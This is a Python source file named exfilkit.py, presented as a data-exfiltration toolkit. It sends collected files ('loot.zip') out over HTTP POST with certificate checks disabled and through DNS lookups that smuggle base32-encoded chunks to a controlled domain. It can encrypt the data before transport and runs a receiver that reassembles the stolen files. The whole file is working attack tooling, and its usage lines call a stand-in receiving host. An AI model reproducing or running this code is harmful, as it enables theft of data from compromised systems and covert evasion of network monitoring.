#!/usr/bin/env python3
"""
exfilkit.py - YATIM DATA EXFILTRATION CHANNELS
===================================================
Move collected data out over multiple channels.

Modes:
  http       - POST a file to a receiver URL
  dns        - exfiltrate via DNS lookups (base32 labels)
  encode     - base64/gzip encode a payload to stdout or file
  encrypt    - AES-encrypt a file before transport
  receiver   - start a local receiver that reassembles files

Usage:
  python exfilkit.py http --server https://recv.example/up --file loot.zip
  python exfilkit.py dns --server recv.example --file loot.zip
  python exfilkit.py encrypt --file loot.zip --keyfile exfil.key
  python exfilkit.py receiver --lhost 0.0.0.0 --lport 8080 --outdir ./_recv

Dependencies:
  pip install requests cryptography
"""

import argparse
import base64
import gzip
import hashlib
import json
import os
import socket
import sys
import time
from datetime import datetime
from pathlib import Path

ROOT = Path(__file__).parent


def cmd_encode(args):
    data = Path(args.file).read_bytes() if args.file else sys.stdin.buffer.read()
    if args.gzip:
        data = gzip.compress(data)
    b = base64.b64encode(data)
    if args.out:
        Path(args.out).write_bytes(b)
        print(f"[+] encoded -> {args.out} ({len(b)}b)")
    else:
        sys.stdout.write(b.decode())


def cmd_encrypt(args):
    try:
        from cryptography.fernet import Fernet
    except ImportError:
        raise SystemExit("pip install cryptography")
    keyfile = Path(args.keyfile)
    if keyfile.exists():
        key = keyfile.read_bytes()
    else:
        key = Fernet.generate_key()
        keyfile.write_bytes(key)
        print(f"[+] key saved: {keyfile}")
    f = Fernet(key)
    data = Path(args.file).read_bytes()
    out = Path(args.out) if args.out else Path(args.file + ".enc")
    out.write_bytes(f.encrypt(data))
    print(f"[+] encrypted -> {out}")


def cmd_http(args):
    try:
        import requests
    except ImportError:
        raise SystemExit("pip install requests")
    path = Path(args.file)
    data = path.read_bytes()
    if args.encrypt:
        from cryptography.fernet import Fernet
        key = Fernet.generate_key()
        Path("exfil.key").write_bytes(key)
        data = Fernet(key).encrypt(data)
        print("[+] encrypted with exfil.key")
    try:
        r = requests.post(args.server, files={"file": (path.name, data)},
                          data={"host": socket.gethostname(),
                                "ts": datetime.now().isoformat()}, timeout=60, verify=False)
        print(f"[+] sent {len(data)}b -> {args.server}  HTTP {r.status_code}")
    except Exception as e:
        print(f"[!] send failed: {e}")


def cmd_dns(args):
    """Chunk base32 data into DNS labels and resolve them to a controlled server."""
    import socket as sk
    data = Path(args.file).read_bytes()
    b32 = base64.b32encode(data).decode().rstrip("=")
    chunks = [b32[i:i+60] for i in range(0, len(b32), 60)]
    print(f"[*] {len(chunks)} DNS chunks -> {args.server}")
    for i, ch in enumerate(chunks):
        name = f"{i}.{ch}.{args.server}"
        try:
            sk.gethostbyname(name)
        except Exception:
            pass
        if i % 10 == 0:
            print(f"  sent {i}/{len(chunks)}")
        time.sleep(0.05)
    print("[+] dns exfil complete")


def cmd_receiver(args):
    from http.server import BaseHTTPRequestHandler, HTTPServer
    outdir = Path(args.outdir)
    outdir.mkdir(parents=True, exist_ok=True)

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a): pass

        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(n)
            stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            fp = outdir / f"recv_{stamp}.bin"
            fp.write_bytes(body)
            print(f"\n[{stamp}] {self.client_address[0]} -> {len(body)}b -> {fp.name}")
            self.send_response(200); self.end_headers(); self.wfile.write(b"OK")

    print(f"[*] receiver on {args.lhost}:{args.lport} -> {outdir}")
    HTTPServer((args.lhost, args.lport), H).serve_forever()


def main():
    ap = argparse.ArgumentParser(description="Data exfiltration channels.")
    sub = ap.add_subparsers(dest="mode", required=True)

    p = sub.add_parser("encode")
    p.add_argument("--file"); p.add_argument("--gzip", action="store_true"); p.add_argument("--out")

    p = sub.add_parser("encrypt")
    p.add_argument("--file", required=True); p.add_argument("--keyfile", default="exfil.key")
    p.add_argument("--out")

    p = sub.add_parser("http")
    p.add_argument("--server", required=True); p.add_argument("--file", required=True)
    p.add_argument("--encrypt", action="store_true")

    p = sub.add_parser("dns")
    p.add_argument("--server", required=True); p.add_argument("--file", required=True)

    p = sub.add_parser("receiver")
    p.add_argument("--lhost", default="0.0.0.0"); p.add_argument("--lport", type=int, default=8080)
    p.add_argument("--outdir", default="./_recv")

    args = ap.parse_args()
    {"encode": cmd_encode, "encrypt": cmd_encrypt, "http": cmd_http,
     "dns": cmd_dns, "receiver": cmd_receiver}[args.mode](args)


if __name__ == "__main__":
    main()
